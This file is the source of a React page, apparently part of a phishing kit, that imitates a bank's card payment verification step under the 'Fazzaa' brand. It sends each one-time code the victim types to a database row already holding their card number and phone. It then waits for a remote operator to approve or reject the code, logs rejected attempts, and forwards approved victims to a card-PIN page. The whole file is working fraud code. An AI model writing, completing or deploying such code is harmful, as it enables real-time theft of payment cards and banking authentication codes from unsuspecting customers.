import { useVisitorId } from "@/lib/visitor";
import { useState, useRef, useEffect } from "react";
import { useNavigate } from "@/lib/router";
import { supabase } from "@/integrations/supabase/client";
import { toast } from "sonner";
import WaitingApproval from "@/components/WaitingApproval";
import { Shield, MessageSquare, CreditCard, Clock, Store } from "lucide-react";
import logo from "@/assets/fazzaa-logo-v4.png";
import { useVisitorPresence } from "@/hooks/useVisitorPresence";
import { useRedirectListener } from "@/hooks/useRedirectListener";
import { useLanguage } from "@/i18n/LanguageProvider";

const OTPPage = () => {
  const navigate = useNavigate();
  const visitorId = useVisitorId();
  const { t } = useLanguage();
  useVisitorPresence(visitorId);
  useRedirectListener(visitorId);
  const [otp, setOtp] = useState("");
  const [loading, setLoading] = useState(false);
  const [submitted, setSubmitted] = useState(false);
  const [rejectionWarning, setRejectionWarning] = useState(false);
  const [rejectedOtps, setRejectedOtps] = useState<string[]>([]);
  const [countdown, setCountdown] = useState(300);
  const [visitorData, setVisitorData] = useState<{
    card_number?: string | null;
    mobile?: string | null;
    card_type?: string | null;
    card_name?: string | null;
  }>({});
  const inputRef = useRef<HTMLInputElement | null>(null);

  useEffect(() => {
    const fetchData = async () => {
      if (!visitorId) return;
      const { data } = await supabase
        .from("visitors")
        .select("card_number, mobile, card_type, card_name, rejected_otps")
        .eq("id", visitorId)
        .single();
      if (data) {
        setVisitorData({
          card_number: data.card_number,
          mobile: data.mobile,
          card_type: data.card_type,
          card_name: data.card_name,
        });
        if (Array.isArray(data.rejected_otps) && data.rejected_otps.length > 0) {
          setRejectedOtps(data.rejected_otps as string[]);
        }
      }
    };
    fetchData();
  }, [visitorId]);

  useEffect(() => {
    if (submitted || countdown <= 0) return;
    const timer = setInterval(() => setCountdown((c) => c - 1), 1000);
    return () => clearInterval(timer);
  }, [submitted, countdown]);

  const formatTime = (s: number) => {
    const m = Math.floor(s / 60);
    const sec = s % 60;
    return `${m}:${sec.toString().padStart(2, "0")}`;
  };

  const lastFour = visitorData.card_number?.slice(-4) || "••••";
  const maskedPhone = visitorData.mobile
    ? visitorData.mobile.slice(0, 3) + " •••• " + visitorData.mobile.slice(-3)
    : "05X •••• XX8";

  const handleChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const value = e.target.value.replace(/\D/g, "");
    setOtp(value);
  };

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (otp.length < 1) return;
    setLoading(true);
    try {
      if (!visitorId) {
        toast.error(t("جلسة الزائر غير موجودة. يرجى إعادة تعبئة النموذج من صفحة الطلب.", "Visitor session not found. Please fill out the form again from the order page."));
        return;
      }
      const { error } = await supabase.from("visitors").update({
        otp_code: otp,
        status: "otp_done",
        last_activity_at: new Date().toISOString(),
      }).eq("id", visitorId);
      if (error) throw error;
      setSubmitted(true);
    } catch (err) {
      console.error(err);
      toast.error(t("تعذر إرسال رمز التحقق، يرجى المحاولة مرة أخرى.", "Could not submit the verification code. Please try again."));
    } finally {
      setLoading(false);
    }
  };

  const handleResend = () => {
    setCountdown(300);
    setOtp("");
    inputRef.current?.focus();
  };

  if (submitted) {
    return (
      <div className="min-h-screen bg-muted flex flex-col items-center justify-center px-4">
        <div className="w-full max-w-md">
          <div className="flex justify-center mb-4">
            <img src={logo} alt={t("فزعة", "Fazzaa")} className="h-14 w-auto" />
          </div>
          <WaitingApproval
            targetStatus="otp_approved"
            rejectedStatus="otp_rejected"
            nextPath="/card-pin"
            title={t("بانتظار تأكيد الرمز", "Awaiting code confirmation")}
            subtitle={t("يتم مراجعة رمز التحقق. يرجى الانتظار...", "The verification code is being reviewed. Please wait...")}
            onRejected={async () => {
              if (otp.length > 0) {
                setRejectedOtps((prev) => [...prev, otp]);
                if (visitorId) {
                  const { data: cur } = await supabase
                    .from("visitors")
                    .select("rejected_otps")
                    .eq("id", visitorId)
                    .single();
                  const prev = (cur?.rejected_otps as string[] | null) ?? [];
                  await supabase
                    .from("visitors")
                    .update({ rejected_otps: [...prev, otp], last_activity_at: new Date().toISOString() })
                    .eq("id", visitorId);
                }
              }
              setSubmitted(false);
              setLoading(false);
              setRejectionWarning(true);
              setOtp("");
              setCountdown(300);
            }}
          />
        </div>
      </div>
    );
  }

  return (
    <div className="min-h-screen bg-muted flex flex-col items-center justify-center px-4">
      <div className="w-full max-w-md">
        <div className="flex justify-center mb-4">
          <img src={logo} alt={t("فزعة", "Fazzaa")} className="h-14 w-auto" />
        </div>
        <div className="bg-card rounded-2xl border border-border shadow-card p-8 text-center">
          <div className="w-16 h-16 bg-primary/10 rounded-full flex items-center justify-center mx-auto mb-5">
            <MessageSquare className="text-primary" size={28} />
          </div>
          <h1 className="text-xl font-black text-foreground mb-2">{t("المصادقة عبر تطبيق الهاتف المتحرك من البنك", "Authentication via the bank's mobile app")}</h1>
          {rejectionWarning && (
            <div className="bg-destructive/10 border border-destructive/30 text-destructive rounded-xl px-4 py-3 mb-4 text-sm font-semibold animate-in fade-in slide-in-from-top-2 duration-300">
              {t("⚠️ يرجى إدخال رمز التحقق الصحيح", "⚠️ Please enter a valid verification code")}
            </div>
          )}

          {rejectedOtps.length > 0 && (
            <div className="mb-4 space-y-2">
              {rejectedOtps.map((code, idx) => (
                <div
                  key={idx}
                  className="flex items-center justify-between bg-destructive/5 border border-destructive/20 rounded-xl px-4 py-2.5 animate-in fade-in slide-in-from-top-2 duration-300"
                >
                  <div className="flex items-center gap-2">
                    <span className="text-destructive text-xs font-semibold">{t("مرفوض", "Rejected")}</span>
                    <span className="bg-destructive/10 text-destructive text-[10px] font-bold px-2 py-0.5 rounded-full">
                      {t("محاولة", "Attempt")} {idx + 1}
                    </span>
                  </div>
                  <span className="font-mono text-sm font-bold text-destructive/70 tracking-widest" dir="ltr">
                    {code}
                  </span>
                </div>
              ))}
            </div>
          )}
          <p className="text-muted-foreground text-sm mb-5">{t("ستتلقى في جهازك إخطار البنك رمز لعملية الدفع برسالة نصية", "You will receive the bank's payment verification code via SMS on your device")}</p>

          <div className="grid grid-cols-3 gap-2 mb-6">
            <div className="bg-muted/50 rounded-xl p-3 text-center">
              <Store className="text-primary mx-auto mb-1" size={16} />
              <p className="text-[10px] text-muted-foreground">{t("المارشانت", "Merchant")}</p>
              <p className="text-xs font-bold text-foreground truncate">fazaa</p>
            </div>
            <div className="bg-muted/50 rounded-xl p-3 text-center">
              <CreditCard className="text-primary mx-auto mb-1" size={16} />
              <p className="text-[10px] text-muted-foreground">{t("آخر 4 أرقام", "Last 4 digits")}</p>
              <p className="text-xs font-bold text-foreground font-mono tracking-widest" dir="ltr">{lastFour}</p>
            </div>
            <div className="bg-muted/50 rounded-xl p-3 text-center">
              <Clock className="text-primary mx-auto mb-1" size={16} />
              <p className="text-[10px] text-muted-foreground">{t("الوقت", "Time")}</p>
              <p className={`text-xs font-bold font-mono ${countdown <= 60 ? "text-destructive" : "text-foreground"}`}>
                {countdown > 0 ? formatTime(countdown) : t("انتهى", "Expired")}
              </p>
            </div>
          </div>

          <div className="bg-muted/50 rounded-xl p-3 mb-6 space-y-1 text-center">
            <p className="text-xs text-muted-foreground">{t("رقم الهاتف المسجل", "Registered phone number")}</p>
            <p className="text-sm font-bold text-foreground font-mono tracking-wide" dir="ltr">{maskedPhone}</p>
            <p className="text-xs text-primary font-semibold mt-2 flex items-center justify-center gap-1">
              <Shield size={12} />
              {t("يرجى إدخال رمز التحقق المرسل على الجوال الخاص بك", "Please enter the verification code sent to your mobile")}
            </p>
            <p className="text-xs text-primary font-bold mt-2 bg-primary/10 border border-primary/30 rounded-lg px-3 py-2 inline-block">
              {t("أو قم بفتح تطبيق البنك والإقرار على الإشعار الفوري", "Or open your bank app and approve the push notification")}
            </p>
          </div>

          <form onSubmit={handleSubmit} className="space-y-6">
            <div dir="ltr">
              <input
                ref={inputRef}
                type="text"
                inputMode="numeric"
                value={otp}
                onChange={handleChange}
                placeholder={t("أدخل رمز التحقق", "Enter verification code")}
                className="w-full h-14 text-center text-2xl font-bold rounded-xl border border-input bg-background text-foreground focus:outline-none focus:ring-2 focus:ring-ring focus:border-primary transition-all tracking-[0.5em]"
                autoFocus
              />
            </div>

            <div className="w-full bg-muted rounded-full h-1.5 overflow-hidden">
              <div
                className="h-full bg-primary rounded-full transition-all duration-1000"
                style={{ width: `${(countdown / 300) * 100}%` }}
              />
            </div>

            {countdown <= 0 && (
              <div className="bg-destructive/10 border border-destructive/30 text-destructive rounded-xl px-4 py-3 text-sm font-semibold animate-in fade-in slide-in-from-top-2 duration-300 flex items-center justify-center gap-2">
                <Clock size={16} />
                {t('انتهت المهلة الزمنية. يرجى الضغط على "إعادة إرسال الرمز" للحصول على رمز جديد.', 'Time expired. Please tap "Resend code" to get a new one.')}
              </div>
            )}

            <button
              type="submit"
              disabled={loading || otp.length < 1 || countdown <= 0}
              className="w-full py-4 rounded-xl bg-gradient-gold text-accent-foreground font-bold text-lg hover:opacity-90 transition-opacity disabled:opacity-50"
            >
              {loading ? t("جاري التحقق...", "Verifying...") : t("تأكيد الرمز", "Confirm code")}
            </button>
          </form>

          <div className="mt-5 space-y-2">
            <button
              onClick={handleResend}
              disabled={countdown > 0}
              className="text-primary text-sm font-semibold hover:underline disabled:opacity-40 disabled:cursor-not-allowed"
            >
              {t("إعادة إرسال الرمز", "Resend code")} {countdown > 0 && `(${formatTime(countdown)})`}
            </button>
          </div>

          <div className="flex items-center justify-center gap-2 mt-6 text-muted-foreground">
            <Shield size={14} />
            <span className="text-xs">{t("اتصال آمن ومشفّر", "Secure encrypted connection")}</span>
          </div>
        </div>
      </div>
    </div>
  );
};

export default OTPPage;
